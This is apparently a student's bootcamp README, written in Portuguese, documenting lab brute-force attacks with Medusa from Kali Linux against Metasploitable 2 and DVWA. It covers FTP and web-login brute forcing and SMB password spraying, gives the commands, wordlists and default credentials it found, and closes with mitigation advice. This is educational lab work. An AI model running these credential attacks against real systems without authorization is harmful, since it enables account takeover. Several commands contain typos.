# bootcamp_dio_cyberseguran-a
Criando um Ataque Brute Force de senhas com Medusa e Kali Linux

🔐 Simulação de Ataques de Força Bruta com Kali Linux e Medusa
📌 Descrição do Projeto

Este projeto tem como objetivo implementar, documentar e analisar ataques de força bruta em um ambiente controlado, utilizando o sistema operacional Kali Linux e a ferramenta Medusa, em conjunto com a máquina vulnerável Metasploitable 2 e a aplicação web Damn Vulnerable Web Application (DVWA).

O objetivo principal é compreender como funcionam ataques de autenticação automatizada, validar vulnerabilidades e identificar medidas eficazes de mitigação.

⚠️ Este projeto foi realizado exclusivamente em ambiente controlado para fins educacionais.

🖥️ Ambiente Utilizado
Virtualização

Software: VirtualBox

Máquinas virtuais:
| Máquina | Função   | Sistema          |
| ------- | -------- | ---------------- |
| VM 1    | Atacante | Kali Linux       |
| VM 2    | Alvo     | Metasploitable 2 |

Configuração de Rede

Tipo: Host-Only Adapter

Objetivo: isolamento do ambiente e comunicação entre as VMs

Verificação de Conectividade

  Identificação do IP:
   - ip a
  
  Teste de conexão:
   - ping -c 3 192.168.56.102
  
  Scan de portas:
   - nmap -sV -p 192.168.56.102
  
  Serviços identificados:
  - FTP – porta 21
  - HTTP – porta 80
  - SMB – porta 445

# 🚨 Ataque 1 – Força Bruta em FTP
## Criação das Wordlists

### users.txt
  - msfadmin
  - admin
  - user
  - test
  
### passwords.txt
  - msfadmin
  - 123456
  - admin
  - password

## Execução do Ataque
- medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 6

## Resultado

  Credenciais válidas encontradas:
  - msfadmin : msfadmin

  Validação:
  - ftp 192.168.56.102

## Vulnerabilidades identificadas
- Senha fraca
- Sem bloqueio por tentativas
- Sem proteção contra brute force

# 🌐 Ataque 2 – Força Bruta em Login Web (DVWA)
## Acesso ao DVWA
- http://192.168.56.101/dvwa/login.php

### Configuração:

Security level: LOW

## Execução com Medusa
- medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username-^USER^&password=^PASS^&login_LOGIN' \
  -m 'FAIL-login failed' t 6


## Resultado

Credenciais padrão identificadas com sucesso.

# Vulnerabilidades identificadas
- Ausência de CAPTCHA
- Sem limitação de tentativas
- Senhas fracas
- Falta de MFA

# 🗂️ Ataque 3 – Password Spraying em SMB
## Enumeração de usuários

Exemplo:
- enum4linux -a 192.168.56.102 | tee enum4_output.txt
- less enum4_output.txt

## Usuários identificados foram adicionados ao arquivo:
- smb_users.txt
- echo -e 'user\nmsfadmin\nservice' > smb_users.txt
- echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt

Execução do ataque
- medusa -h 192.168.56.102 -U users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50


## Resultado

Contas vulneráveis identificadas com senha fraca.

## Técnica utilizada

Password spraying:
- Uma senha comum
- Testada contra vários usuários
- Reduz chance de bloqueio

📊 Comandos Utilizados
| Ferramenta | Função                 |
| ---------- | ---------------------- |
| nmap       | Scan de portas         |
| medusa     | Ataque brute force     |
| enum4linux | Enumeração de usuários |
| ftp        | Validação de acesso    |

# 🛡️ Medidas de Mitigação
## FTP
- Implementar bloqueio por tentativas
- Utilizar senhas fortes
- Utilizar autenticação por chave
- Desabilitar FTP se não necessário

## Aplicações Web
- Implementar CAPTCHA
- Limitar tentativas de login
- Implementar MFA
- Mensagens de erro genéricas

## SMB
- Política de senha forte
- Bloqueio por tentativas
- Monitoramento de logs
- Desabilitar SMBv1

# 📚 Aprendizados

Este projeto permitiu compreender:

- Funcionamento de ataques brute force
- Técnicas de password spraying
- Importância da enumeração
- Impacto de senhas fracas
- Importância de políticas de segurança

Também foi possível entender como atacantes exploram serviços mal configurados e como implementar medidas de defesa eficazes.

✅ Conclusão

Todos os objetivos do desafio foram concluídos com sucesso:
- ✔ Ambiente configurado corretamente
- ✔ Ataques realizados com Medusa
- ✔ Wordlists criadas
- ✔ Credenciais vulneráveis identificadas
- ✔ Testes documentados
- ✔ Medidas de mitigação propostas

O projeto proporcionou experiência prática em segurança ofensiva e defensiva, reforçando conceitos fundamentais de autenticação e proteção de sistemas.

⚠️ Aviso Legal

Este projeto foi realizado exclusivamente para fins educacionais em ambiente controlado.
Não utilize essas técnicas em sistemas sem autorização.


